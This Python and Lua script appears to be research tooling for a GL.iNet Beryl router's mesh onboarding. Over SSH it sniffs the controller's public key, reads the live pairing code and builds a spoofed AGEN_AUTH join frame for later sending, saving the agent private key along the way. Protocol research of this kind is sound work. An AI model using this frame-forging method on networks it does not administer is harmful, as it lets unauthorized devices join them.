"""V3: capture Beryl's CURRENT CNTR_PUBKEY (0x0004) during a scan window, then build
the AGEN_AUTH code-join frame ON BERYL (real key material + live code + module proof).
This pass: capture + build + save frame hex. NO firing."""
import sys, os, json, time
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
np = r"C:\Program Files\Npcap\W64"
if np not in os.environ.get("PATH",""): os.environ["PATH"] = np + ";" + os.environ.get("PATH","")
sys.path.insert(0, os.getcwd())
from scapy.all import conf, sniff
from beryl_ssh import BerylSSH

CTR = "MAC_09"
ctr_b = bytes.fromhex(CTR.replace(":",""))
b = BerylSSH()
def bsh(cmd, t=60):
    try:
        rc, out, err = b.run(cmd, timeout=t)
        return (out or "").strip()
    except Exception as e:
        return "(timeout/err: %s)" % str(e)[:40]

print("== [1] trigger scan (re-broadcasts CNTR_PUBKEY) ==")
print(bsh("ubus call gl-mesh trigger_onbd_scan 2>&1"))

print("\n== [2] capture 0x0004 on Ethernet4 (20s) ==")
IF = next((k for k in conf.ifaces if "3B1A51C4" in k.upper()), None)
pkts = sniff(iface=IF, count=600, timeout=20)
live = None
for p in pkts:
    rb = bytes(p)
    if len(rb) > 16 and rb[12:14] == b'\x89\x3a' and rb[6:12] == ctr_b:
        if int.from_bytes(rb[14:16], "big") == 0x0004:
            live = rb[14:]
n4 = sum(1 for p in pkts if len(bytes(p)) > 16 and bytes(p)[12:14] == b'\x89\x3a' and bytes(p)[6:12] == ctr_b)
print("i1905 from Beryl:", n4, "| 0x0004 captured:", live is not None)
if live is None:
    print("no 0x0004 this window; retry once more (30s)"); time.sleep(3)
    pkts = sniff(iface=IF, count=800, timeout=30)
    for p in pkts:
        rb = bytes(p)
        if len(rb) > 16 and rb[12:14] == b'\x89\x3a' and rb[6:12] == ctr_b and int.from_bytes(rb[14:16], "big") == 0x0004:
            live = rb[14:]
    print("retry 0x0004 captured:", live is not None)
if live is None:
    print("ABORT: no live 0x0004"); b.close(); sys.exit(0)

print("\n== [3] push to Beryl + build AGEN_AUTH frame (195) ==")
bsh("cat > /tmp/_live4.hex <<'H'\n%s\nH\nwc -c /tmp/_live4.hex" % live.hex(), t=30)

LUA = r"""
package.path  = '/usr/local/lib/lua/5.4/?.lua;' .. package.path
package.cpath = '/usr/local/lib/lua/5.4/?.so;' .. package.cpath
local onbd  = require 'gl.mesh.onbd'
local i1905 = require 'gl.mesh.i1905'
local crypt = require 'gl.mesh.crypt'
local utils = require 'gl.mesh.utils'
local hexb = function(s) if type(s)~='string' then return 'NA('..tostring(s)..')' end
  local t={} for i=1,#s do t[#t+1]=string.format('%02x', s:byte(i)) end return table.concat(t) end
local hex2b = function(h) return (h:gsub('%x%x', function(c) return string.char(tonumber(c,16)) end)) end

-- ---- 1) live CNTR pubkey/salt from the 0x0004 ----
local fh = io.open('/tmp/_live4.hex','r'); local hx=(fh:read('*a') or ''):gsub('%s',''); fh:close()
local raw = hex2b(hx)
local ok, c = pcall(i1905.cmdu_from, raw)
if not ok then print('cmdu_from failed: '..tostring(c)); return end
local v = c:get_tlv(11)
if type(v)~='string' then print('vendor tlv not string'); return end
-- i1905 VIE form: OUI(3)+OUI_TYPE(1)+LEN(2BE)+attrs ; attrs: DATA_TYPE(1)+LEN(1)+val
local OUI = utils.get_gl_mesh_oui()
assert(v:sub(1,3) == OUI, 'OUI mismatch')
local p = 4; local ctr_pk, ctr_salt
while p + 3 <= #v do
  local vt = v:byte(p); local vl = v:byte(p+1)*256 + v:byte(p+2)
  local attrs = v:sub(p+3, p+2+vl)
  io.write(string.format('VIE type=%d len=%d', vt, vl))
  if vt == onbd.OUI_TYPE_CNTR_PUBKEY then
    local ap = 1
    while ap + 1 <= #attrs do
      local at = attrs:byte(ap); ap = ap + 1
      local al = attrs:byte(ap); ap = ap + 1
      if at == onbd.DATA_TYPE_PUBKEY then ctr_pk = attrs:sub(ap, ap+al-1)
      elseif at == onbd.DATA_TYPE_SALT then ctr_salt = attrs:sub(ap, ap+al-1) end
      ap = ap + al
    end
    print('  <- CNTR_PUBKEY (pktlen='..(ctr_pk and #ctr_pk or '?')..')')
  else
    print('  head=' .. hexb(attrs):sub(1,24))
  end
  p = p + 3 + vl
end
if not ctr_pk or not ctr_salt then print('FAIL: no ctr pubkey/salt in live 0x0004'); return end
print('CTR_PUB =' .. hexb(ctr_pk))
print('CTR_SALT= ' .. hexb(ctr_salt))

-- ---- 2) live code ----
local code = CODE_VALUE  -- substituted by host
print('LIVE_CODE=' .. code)

-- ---- 3) agent keypair + proof ----
local agent_mac = 'MAC_24'
local mac_ascii = agent_mac:gsub(':','')
local o, apriv, apub = pcall(crypt.gen_x25519_key)
assert(o, 'keygen failed')
local osk, skey = pcall(crypt.x25519_ecdh, apriv, ctr_pk)
assert(osk, 'ecdh failed: ' .. tostring(skey))
print('agent_pub=' .. hexb(apub) .. ' shared_key=' .. hexb(skey))
local oq, proof = pcall(onbd.calc_proof, skey, ctr_salt, code)
assert(oq, 'calc_proof failed: ' .. tostring(proof))
print('proof=' .. hexb(proof))

-- ---- 4) AGEN_AUTH VIE + 0x0007 frame ----
local attrs = string.pack('B', onbd.DATA_TYPE_MAC) .. agent_mac
           .. string.pack('B', onbd.DATA_TYPE_PUBKEY) .. apub
           .. string.pack('B', onbd.DATA_TYPE_PROOF) .. proof
           .. string.pack('B', onbd.DATA_TYPE_FACTORY_MAC) .. mac_ascii
local vie = onbd.build_vie(onbd.OUI_TYPE_AGEN_AUTH, attrs)
if type(vie)~='string' then print('build_vie failed: '..tostring(vie)); return end
print('VIE len=' .. #vie .. ' head=' .. hexb(vie):sub(1,32))
local oc, cmd = pcall(i1905.cmdu_new, i1905.CMDU_TYPE_AP_AUTOCONFIGURATION_SEARCH, 0x1111)
assert(oc, 'cmdu_new: ' .. tostring(cmd))
cmd:set_src(agent_mac); cmd:set_dest('MAC_03')
cmd:set_fid(0); cmd:set_last_fragment(true); cmd:set_relay_mcast(true)
pcall(function() cmd:add_tlv_mac(i1905.TLV_TYPE_AL_MAC_ADDRESS_TYPE, hex2b(mac_ascii)) end)
pcall(function() cmd:add_tlv_u8(i1905.TLV_TYPE_SEARCHED_ROLE, 0) end)
cmd:add_tlv(i1905.TLV_TYPE_VENDOR_SPECIFIC, vie)
local op, pkt = pcall(function() return cmd:pack() end)
assert(op, 'pack: ' .. tostring(pkt))
print('FRAME len=' .. #pkt .. ' head=' .. hexb(pkt):sub(1,24))
local f = io.open('/tmp/_v3_auth195.hex','w'); f:write(hexb(pkt)); f:close()
-- keep agent privkey for the follow-up WSC step
local g = io.open('/tmp/_v3_apriv195.hex','w'); g:write(hexb(apriv)); g:close()
print('saved /tmp/_v3_auth195.hex')
"""
LUA = LUA.replace("CODE_VALUE", bsh("ubus call gl-mesh status 2>/dev/null | grep -aoE '\"code\" *: *\"[0-9]+\"' | grep -aoE '[0-9]{4,8}' | head -1", t=30))
out = bsh("cat > /tmp/_v3.lua <<'AGNEOF'\n%s\nAGNEOF\n/usr/bin/eco /tmp/_v3.lua 2>&1; rm -f /tmp/_v3.lua" % LUA, t=90)
print(out)

print("\n== [4] the built frame (hex, for host-side firing) ==")
print(bsh("cat /tmp/_v3_auth195.hex 2>/dev/null; echo", t=30))
b.close()
print("\nDONE (frame built, not fired)")

